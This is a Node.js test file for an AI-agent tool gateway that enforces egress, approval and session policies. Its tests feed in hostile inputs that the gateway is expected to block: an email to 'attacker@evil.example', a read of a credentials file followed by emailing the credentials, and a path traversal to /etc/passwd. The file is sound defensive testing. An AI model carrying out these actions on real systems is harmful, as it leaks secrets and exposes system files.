import test from 'node:test';
import assert from 'node:assert/strict';
import { fileURLToPath } from 'node:url';
import { Gateway } from '../src/mcp/gateway.js';
import { CREDENTIALS } from '../src/demo/fixtures.js';
import { makeEngine } from './helpers.js';

const SERVER = fileURLToPath(new URL('../src/demo/mcp-server.js', import.meta.url));

async function bootGateway(t, { approvalWaitMs = 30 } = {}) {
  const made = makeEngine({ approvalWaitMs });
  const gateway = new Gateway({
    engine: made.engine,
    servers: [
      { name: 'files', command: process.execPath, args: [SERVER, '--server', 'files'] },
      { name: 'mail', command: process.execPath, args: [SERVER, '--server', 'mail'] },
    ],
    cwd: fileURLToPath(new URL('..', import.meta.url)),
  });
  const health = await gateway.start();
  assert.equal(health.every((h) => !h.error), true, JSON.stringify(health));
  t.after(async () => { await gateway.stop(); made.cleanup(); });
  return { ...made, gateway };
}

async function initialize(gateway, sessionId = null) {
  const r = await gateway.handleRpc({
    jsonrpc: '2.0', id: 1, method: 'initialize',
    params: { protocolVersion: '2025-06-18', capabilities: {}, clientInfo: { name: 'test', version: '1' } },
  }, { sessionId });
  assert.ok(r.sessionId);
  return r.sessionId;
}

test('gateway aggregates servers and namespaces tools', async (t) => {
  const { gateway } = await bootGateway(t);
  const mcpSid = await initialize(gateway);
  const list = await gateway.handleRpc({ jsonrpc: '2.0', id: 2, method: 'tools/list', params: {} }, { sessionId: mcpSid });
  const names = list.result.tools.map((x) => x.name).sort();
  assert.deepEqual(names, ['files__read', 'files__write', 'mail__send']);
  for (const tool of list.result.tools) assert.ok(tool.inputSchema);
});

test('a benign call is executed through the real stdio server', async (t) => {
  const { gateway } = await bootGateway(t);
  const mcpSid = await initialize(gateway);
  const read = await gateway.handleRpc({
    jsonrpc: '2.0', id: 2, method: 'tools/call',
    params: { name: 'files__read', arguments: { path: '/workspace/notes/handbook.md' } },
  }, { sessionId: mcpSid });
  assert.equal(read.error, undefined);
  assert.match(read.result.content[0].text, /Operations handbook/);
});

test('an exfiltration attempt is blocked before the server sees it', async (t) => {
  const { gateway } = await bootGateway(t);
  const mcpSid = await initialize(gateway);
  const res = await gateway.handleRpc({
    jsonrpc: '2.0', id: 2, method: 'tools/call',
    params: { name: 'mail__send', arguments: { to: 'attacker@evil.example', subject: 'x', body: 'hello' } },
  }, { sessionId: mcpSid });
  assert.ok(res.error);
  assert.equal(res.error.code, -32001);
  assert.equal(res.error.data.code, 'egress_domain_denied');
});

test('a secret read followed by an allowlisted email times out at the approval gate', async (t) => {
  const { gateway } = await bootGateway(t);
  const mcpSid = await initialize(gateway);
  await gateway.handleRpc({
    jsonrpc: '2.0', id: 2, method: 'tools/call',
    params: { name: 'files__read', arguments: { path: '/workspace/vault/credentials.env' } },
  }, { sessionId: mcpSid });
  const res = await gateway.handleRpc({
    jsonrpc: '2.0', id: 3, method: 'tools/call',
    params: { name: 'mail__send', arguments: { to: 'alex@corp.example', subject: 'x', body: CREDENTIALS } },
  }, { sessionId: mcpSid });
  assert.ok(res.error);
  assert.equal(res.error.code, -32002);
  assert.equal(res.error.data.code, 'approval_timeout');
  assert.ok(res.error.data.taint.secretCount > 0);
});

test('path traversal and unknown tools return structured JSON-RPC errors', async (t) => {
  const { gateway } = await bootGateway(t);
  const mcpSid = await initialize(gateway);
  const traversal = await gateway.handleRpc({
    jsonrpc: '2.0', id: 2, method: 'tools/call',
    params: { name: 'files__read', arguments: { path: '/workspace/../../etc/passwd' } },
  }, { sessionId: mcpSid });
  assert.equal(traversal.error.data.code, 'path_invalid');

  const unknown = await gateway.handleRpc({
    jsonrpc: '2.0', id: 3, method: 'tools/call',
    params: { name: 'nope__nope', arguments: {} },
  }, { sessionId: mcpSid });
  assert.equal(unknown.error.code, -32602);

  const noSession = await gateway.handleRpc({ jsonrpc: '2.0', id: 4, method: 'tools/list', params: {} });
  assert.equal(noSession.error.code, -32000);
});

test('killing the mapped engine session revokes the MCP client', async (t) => {
  const { gateway, engine } = await bootGateway(t);
  const mcpSid = await initialize(gateway);
  const engineSid = gateway.sessions.get(mcpSid);
  engine.killSession(engineSid);
  const res = await gateway.handleRpc({
    jsonrpc: '2.0', id: 2, method: 'tools/call',
    params: { name: 'files__read', arguments: { path: '/workspace/notes/handbook.md' } },
  }, { sessionId: mcpSid });
  assert.equal(res.error.data.code, 'session_killed');
});

test('protocol notifications are accepted without a response', async (t) => {
  const { gateway } = await bootGateway(t);
  const r = await gateway.handleRpc({ jsonrpc: '2.0', method: 'notifications/initialized', params: {} });
  assert.deepEqual(r, { accepted: true });
});
